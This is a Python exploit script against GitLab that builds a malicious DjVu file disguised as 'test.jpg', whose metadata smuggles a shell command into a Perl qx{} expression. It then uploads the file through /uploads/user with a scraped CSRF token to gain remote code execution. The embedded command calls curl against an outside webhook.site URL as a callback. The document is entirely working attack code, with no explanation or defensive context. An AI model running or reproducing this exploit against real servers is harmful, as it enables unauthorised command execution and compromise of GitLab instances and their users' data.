
import re
import requests



command = 'curl https://webhook.site/e5ba363a-bda5-461d-ba24-514a86029a42/gitlab'
session = requests.session()
CSRF_PATTERN = re.compile(rb'csrf-token" content="(.*?)" />')

def get_payload(command):
    rce_payload = b'\x41\x54\x26\x54\x46\x4f\x52\x4d'
    rce_payload += (len(command) + 0x55).to_bytes(length=4, byteorder='big', signed=True)
    rce_payload += b'\x44\x4a\x56\x55\x49\x4e\x46\x4f\x00\x00\x00\x0a\x00\x00\x00\x00\x18\x00\x2c\x01\x16\x01\x42\x47\x6a\x70\x00\x00\x00\x00\x41\x4e\x54\x61'
    rce_payload += (len(command) + 0x2f).to_bytes(length=4, byteorder='big', signed=True)
    rce_payload += b'\x28\x6d\x65\x74\x61\x64\x61\x74\x61\x0a\x09\x28\x43\x6f\x70\x79\x72\x69\x67\x68\x74\x20\x22\x5c\x0a\x22\x20\x2e\x20\x71\x78\x7b'
    rce_payload += command.encode()
    rce_payload += b'\x7d\x20\x2e\x20\x5c\x0a\x22\x20\x62\x20\x22\x29\x20\x29\x0a'
    return rce_payload

def csrf_token(  url ):
    response = session.get(f'{url}/users/sign_in', headers={'Origin':url})
    g = CSRF_PATTERN.search(response.content)
    assert g, 'No CSRF Token found'

    return g.group(1).decode()


def gitlab_shell(url):
    files = [('file', ('test.jpg', get_payload(command), 'image/jpeg'))]
    session.post(f'{url}/uploads/user', files=files, headers={'X-CSRF-Token': csrf_token(  url )})



gitlab_shell('http://127.0.0.1:8080')
